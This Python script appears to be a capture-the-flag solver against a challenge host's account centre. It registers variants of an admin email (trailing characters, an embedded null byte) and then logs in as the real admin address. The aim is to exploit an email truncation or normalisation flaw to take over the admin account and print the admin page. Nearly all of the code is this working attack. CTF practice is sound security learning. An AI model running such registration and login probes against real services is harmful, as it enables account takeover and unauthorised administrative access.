"""Truncation / role-check tests for 账号中心."""
from __future__ import annotations

import os

import re
import sys
import time
import uuid

import httpx

T = os.environ.get("ACCT_URL", "https://80-b36fd4fd-0611-4fe5-b079-10c771157ae9.challenge.ctfplus.cn").rstrip("/")


def c() -> httpx.Client:
    return httpx.Client(timeout=20, trust_env=False, verify=False)


def call(fn, *a, **k):
    for _ in range(3):
        try:
            return fn(*a, **k)
        except Exception:
            time.sleep(2)
    return None


def role_of(s: httpx.Client) -> str:
    p = call(s.get, f"{T}/profile")
    if not p:
        return "?"
    m = re.search(r"角色：([^<]+)", p.text)
    return m.group(1).strip() if m else "?"


def try_login(email: str, pw: str) -> tuple[int, str, int]:
    s = c()
    l = call(s.post, f"{T}/login", data={"email": email, "password": pw})
    if not l:
        return -1, "?", -1
    if l.status_code != 302:
        return l.status_code, "", -1
    adm = call(s.get, f"{T}/admin")
    return 302, role_of(s), adm.status_code if adm else -1


def main() -> int:
    tag = uuid.uuid4().hex[:4]
    variants = [
        "admin@account.localX",
        "admin@account.local123",
        f"admin@account.local{tag}",
        "admin@account.local\x00x",
    ]
    for v in variants:
        pw = f"Var{tag}123!"
        s = c()
        r = call(s.post, f"{T}/register", data={"email": v, "password": pw})
        if not r:
            print(f"register {v!r}: ERR")
            continue
        msg = re.sub(r"\s+", " ", r.text)[:60]
        print(f"register {v!r:28} {r.status_code} {msg}")
        if r.status_code != 200:
            continue
        for le in (v, "admin@account.local"):
            st, role, adm = try_login(le, pw)
            print(f"   login {le!r:28} -> {st} role={role} admin={adm}")
            if adm == 200:
                s2 = c()
                call(s2.post, f"{T}/login", data={"email": le, "password": pw})
                page = call(s2.get, f"{T}/admin")
                print("ADMIN PAGE:", re.sub(r"\s+", " ", page.text)[:400] if page else "ERR")
                return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())

